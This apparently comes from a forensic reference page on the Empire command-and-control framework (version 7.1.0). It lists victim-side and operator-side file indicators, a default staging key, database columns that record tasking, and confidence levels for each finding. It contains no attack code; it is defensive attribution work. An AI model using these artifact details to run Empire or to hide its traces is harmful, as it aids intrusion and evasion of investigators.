| `launcher.*`, `Sharpire.exe`, `empire.war`, `com.proxy.initialize` | victim files | low to medium; delivered files are often renamed | `OutFile`, `DaemonName` |
| The data folder, `empire.db`, `agent.log`, `listener_<name>.log` | operator | high: only the server writes them | not an operator choice |

The literal staging key `2c103f2c4ed1e59c0b4e2e01821770fa` in the listener files is not a
victim-side indicator at this commit, because the listener replaces it with the server's own key
at creation. A key found in a launcher can be matched to `config.staging_key` and to the
listener's `options` in a seized database.

AI-driven operation. Empire has no AI or MCP surface at this commit. If an outside program drove
the REST API, `agent_tasks.user_id` would name the Empire user whose token made each call, with
`module_name`, `module_options` and `input` beside it; nothing in those columns says whether a
person or a program sent the request, since an API call has the same shape either way
(inference from the column list). A victim host shows the same artifacts in both cases.

## Confidence

- High for the 7.1.0 folder layout on Linux, the database tables, the log formats and the
  listener, stager and persistence defaults, each read at the cited lines.
- Medium for the macOS and Windows folder names: they rest on the platformdirs reference for its
  latest release, not on the pinned 4.10.0 source, apart from the macOS cache, which Empire's
  own source names.
- Not determined: the 7.0.0 tag; the home folder the server uses under `sudo -E`; whether the
  Docker recipe keeps the database; whether the SQLite `-wal` and `-shm` files outlive a reset;
  what Starkiller keeps in the browser; the plugin registry's contents; the shipped malleable
  profiles; the macOS stagers and the Linux `at_job` and `desktopfile` modules; the C#,
  IronPython and Go agents' behavior on a host; and whether the modules that write temp files
  remove them.
- No Windows event identifier is named on this page; the linked operating-system sections cite
  Microsoft's documentation.
